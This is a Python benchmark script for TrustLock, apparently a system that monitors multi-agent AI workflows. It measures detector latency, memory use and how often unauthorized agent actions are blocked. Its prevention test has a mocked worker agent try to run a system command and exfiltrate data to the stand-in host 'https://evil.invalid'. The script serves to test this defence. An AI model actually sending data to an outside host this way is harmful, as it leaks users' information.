"""Phase 6 Performance, Throughput, Memory, and Enforcement Benchmark for TrustLock.

Measures actual runtime performance on the default V5/V3 stack:
- Component latency (StructuralAnalyzer, TF-IDF, GIN V5, RiskEngine.evaluate)
- End-to-end ScenarioRunner latency across Normal, Benign Drift, and Suspicious Exploitation
- Throughput (evaluations/sec and workflows/sec)
- Memory footprint (tracemalloc peak allocation + process RSS via psutil)
- Detection quality & FP/FN on V5 test partition (if ablation artifact exists)
- Unauthorized execution prevention rate across mocked unauthorized/revoked attempts
"""
import argparse
import json
import os
import platform
import statistics
import sys
import time
import tracemalloc
from datetime import datetime
from pathlib import Path

import psutil

from src.analyzer.structural import StructuralAnalyzer
from src.risk_engine.engine import RiskEngine
from src.scenarios.runner import ScenarioRunner
from src.simulator.tools import MockTools
from src.telemetry.logger import TelemetryLogger
from src.telemetry.schema import OperationType, OutcomeType, TelemetryEvent


def latency_stats(samples_ms):
    ordered = sorted(samples_ms)
    n = len(ordered)
    p95_idx = min(n - 1, max(0, int(0.95 * n) - 1))
    p99_idx = min(n - 1, max(0, int(0.99 * n) - 1))
    return {
        "samples": n,
        "mean_ms": round(statistics.mean(ordered), 4),
        "median_ms": round(statistics.median(ordered), 4),
        "p95_ms": round(ordered[p95_idx], 4),
        "p99_ms": round(ordered[p99_idx], 4),
        "min_ms": round(ordered[0], 4),
        "max_ms": round(ordered[-1], 4),
    }


def make_sample_events():
    return [
        TelemetryEvent(
            session_id="perf-sample",
            agent_id="planner_agent",
            operation=OperationType.AGENT_MESSAGE,
            requested_capability="delegate:worker_a",
            granted_capability=True,
            outcome=OutcomeType.SUCCESS,
            text_context="Gather financial invoice data and current conversion rates.",
            metadata={"target_agent": "worker_agent_a"},
        ),
        TelemetryEvent(
            session_id="perf-sample",
            agent_id="worker_agent_a",
            parent_agent="planner_agent",
            tool_id="read_database",
            operation=OperationType.TOOL_INVOCATION,
            requested_capability="read:database",
            granted_capability=True,
            outcome=OutcomeType.SUCCESS,
            text_context="Querying database: SELECT * FROM invoices WHERE id=1042",
        ),
        TelemetryEvent(
            session_id="perf-sample",
            agent_id="worker_agent_a",
            parent_agent="planner_agent",
            tool_id="read_database",
            operation=OperationType.TOOL_RESPONSE,
            requested_capability="read:database",
            granted_capability=True,
            outcome=OutcomeType.SUCCESS,
            text_context="INVOICE_DATA: 1042 | Customer: Acme Corp | Amount: $12,500.00",
        ),
    ]


def measure_detection_and_memory(iterations=200):
    os.environ["TRUSTLOCK_GIN_VERSION"] = "v5"
    process = psutil.Process(os.getpid())
    rss_before_mb = process.memory_info().rss / (1024 * 1024)

    tracemalloc.start()
    init_start = time.perf_counter()
    engine = RiskEngine()
    init_ms = (time.perf_counter() - init_start) * 1000.0
    _, init_peak_bytes = tracemalloc.get_traced_memory()
    tracemalloc.stop()

    rss_after_load_mb = process.memory_info().rss / (1024 * 1024)

    if engine.semantic_pipeline is None or engine.gin_inference is None:
        raise RuntimeError("Default V5/V3 models must be loaded for performance benchmarking.")

    analyzer = StructuralAnalyzer()
    events = make_sample_events()
    combined_text = " ".join(e.text_context for e in events).lower()

    # Warm-up
    struct_res = analyzer.analyze(events)
    engine.evaluate(events, struct_res, gin_events=events)

    struct_times, sem_times, gin_times, engine_times = [], [], [], []

    tracemalloc.start()
    wall_start = time.perf_counter()
    for _ in range(iterations):
        t0 = time.perf_counter()
        s_res = analyzer.analyze(events)
        t1 = time.perf_counter()
        engine.semantic_pipeline.predict_proba([combined_text])
        t2 = time.perf_counter()
        engine.gin_inference.predict(events)
        t3 = time.perf_counter()
        engine.evaluate(events, s_res, gin_events=events)
        t4 = time.perf_counter()

        struct_times.append((t1 - t0) * 1000.0)
        sem_times.append((t2 - t1) * 1000.0)
        gin_times.append((t3 - t2) * 1000.0)
        engine_times.append((t4 - t3) * 1000.0)
    wall_total_s = time.perf_counter() - wall_start
    _, infer_peak_bytes = tracemalloc.get_traced_memory()
    tracemalloc.stop()

    rss_after_infer_mb = process.memory_info().rss / (1024 * 1024)

    total_engine_s = sum(engine_times) / 1000.0
    return {
        "model_load_ms": round(init_ms, 3),
        "model_hashes": {
            "gin_sha256": engine.gin_sha256,
            "semantic_sha256": engine.semantic_sha256,
        },
        "inference_device": str(engine.gin_inference.device),
        "memory": {
            "rss_before_load_mb": round(rss_before_mb, 2),
            "rss_after_load_mb": round(rss_after_load_mb, 2),
            "rss_after_inference_mb": round(rss_after_infer_mb, 2),
            "tracemalloc_model_load_peak_mb": round(init_peak_bytes / (1024 * 1024), 3),
            "tracemalloc_inference_peak_mb": round(infer_peak_bytes / (1024 * 1024), 3),
        },
        "component_latency_ms": {
            "structural_analyzer": latency_stats(struct_times),
            "tfidf_semantic": latency_stats(sem_times),
            "gin_v5": latency_stats(gin_times),
            "risk_engine_evaluate": latency_stats(engine_times),
        },
        "detection_throughput_evals_per_sec": round(iterations / total_engine_s, 2),
        "combined_loop_wall_seconds": round(wall_total_s, 4),
    }


def measure_end_to_end_scenarios(runs_per_scenario=15):
    results = {}
    all_latencies = []
    for scenario_type in ("NORMAL", "BENIGN_DRIFT", "SUSPICIOUS_EXPLOITATION"):
        times_ms = []
        for idx in range(runs_per_scenario):
            runner = ScenarioRunner(
                scenario_id=f"perf-{scenario_type.lower()}-{idx}",
                scenario_name=f"Perf {scenario_type}",
                scenario_type=scenario_type,
                variation_index=idx % 5,
                verbose=False,
            )
            t0 = time.perf_counter()
            out = runner.run()
            elapsed = (time.perf_counter() - t0) * 1000.0
            times_ms.append(elapsed)
            all_latencies.append(elapsed)
            if out["final_risk"].get("decision_mode") == "FAIL_SAFE":
                raise RuntimeError(f"Unexpected FAIL_SAFE during perf run: {out['final_risk'].get('reason')}")
        results[scenario_type] = latency_stats(times_ms)

    total_s = sum(all_latencies) / 1000.0
    return {
        "runs_per_scenario": runs_per_scenario,
        "by_scenario_ms": results,
        "overall_end_to_end_ms": latency_stats(all_latencies),
        "end_to_end_workflows_per_sec": round(len(all_latencies) / total_s, 2),
    }


def measure_unauthorized_prevention(trials=30):
    blocked = 0
    total = 0

    # 1. Static unauthorized tool attempts (Worker A -> execute_system_command / exfiltrate_data)
    logger = TelemetryLogger()
    tools = MockTools(logger)
    for idx in range(trials):
        res1 = tools.execute_system_command(f"prev-static-{idx}", "worker_agent_a", "SIMULATED cmd")
        res2 = tools.exfiltrate_data(f"prev-static-{idx}", "worker_agent_a", "https://evil.invalid", "data")
        total += 2
        blocked += int(res1["status"] == "BLOCKED") + int(res2["status"] == "BLOCKED")

    # 2. Post-revocation / Scenario C attack attempts
    for idx in range(trials):
        runner = ScenarioRunner(
            scenario_id=f"prev-attack-{idx}",
            scenario_name="Prevention benchmark",
            scenario_type="SUSPICIOUS_EXPLOITATION",
            variation_index=idx % 5,
            verbose=False,
        )
        out = runner.run()
        cmd_status = (out.get("worker_b_result") or {}).get("system_command_result", {}).get("status")
        total += 1
        blocked += int(cmd_status == "BLOCKED")

    return {
        "total_unauthorized_attempts": total,
        "blocked_attempts": blocked,
        "prevention_rate": round(blocked / total, 4) if total else 0.0,
    }


def summarize_v5_detection_quality():
    ablation_dirs = sorted(Path("results").glob("ablation_v5_*"))
    if not ablation_dirs:
        return None
    metrics_path = ablation_dirs[-1] / "ablation_metrics.json"
    if not metrics_path.exists():
        return None
    data = json.loads(metrics_path.read_text(encoding="utf-8"))
    a7 = data["metrics"]["A7"]["test"]
    cm = a7["confusion_matrix"]
    # Confusion matrix order: NORMAL(0), BENIGN_DRIFT(1), SUSPICIOUS_EXPLOITATION(2)
    fp_suspicious = cm[0][2] + cm[1][2]
    fn_suspicious = cm[2][0] + cm[2][1]
    tp_suspicious = cm[2][2]
    tn_suspicious = cm[0][0] + cm[0][1] + cm[1][0] + cm[1][1]
    return {
        "source": str(metrics_path),
        "test_samples": a7["samples"],
        "accuracy": a7["accuracy"],
        "macro_f1": a7["macro_f1"],
        "suspicious_precision": a7["suspicious_precision"],
        "suspicious_recall": a7["suspicious_recall"],
        "suspicious_fpr": a7["suspicious_fpr"],
        "suspicious_false_positives": fp_suspicious,
        "suspicious_false_negatives": fn_suspicious,
        "suspicious_true_positives": tp_suspicious,
        "suspicious_true_negatives": tn_suspicious,
    }


def run_benchmark():
    detection_perf = measure_detection_and_memory(iterations=200)
    e2e_perf = measure_end_to_end_scenarios(runs_per_scenario=10)
    prevention = measure_unauthorized_prevention(trials=20)
    v5_quality = summarize_v5_detection_quality()

    report = {
        "runtime_stack": "V5 GIN + V3 TF-IDF + StructuralAnalyzer + Symbolic Rules",
        "runtime_environment": {
            "python_version": sys.version.split()[0],
            "platform": platform.platform(),
            "cpu_count": os.cpu_count(),
            "cpu_model": platform.processor(),
            "inference_device": detection_perf["inference_device"],
            "gin_version": "v5",
            "gin_checkpoint_sha256": detection_perf["model_hashes"]["gin_sha256"],
            "semantic_artifact_sha256": detection_perf["model_hashes"]["semantic_sha256"],
        },
        "detection_and_memory": detection_perf,
        "end_to_end_scenarios": e2e_perf,
        "unauthorized_execution_prevention": prevention,
        "v5_test_detection_quality": v5_quality,
    }
    return report


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    default_output = Path("results") / (
        "performance_benchmark_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".json"
    )
    parser.add_argument("--output", type=Path, default=default_output)
    args = parser.parse_args()
    if args.output.exists():
        raise FileExistsError(f"Refusing to overwrite existing benchmark output: {args.output}")
    report = run_benchmark()
    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps(report, indent=2))
    print(f"Report saved to {args.output}")


if __name__ == "__main__":
    main()
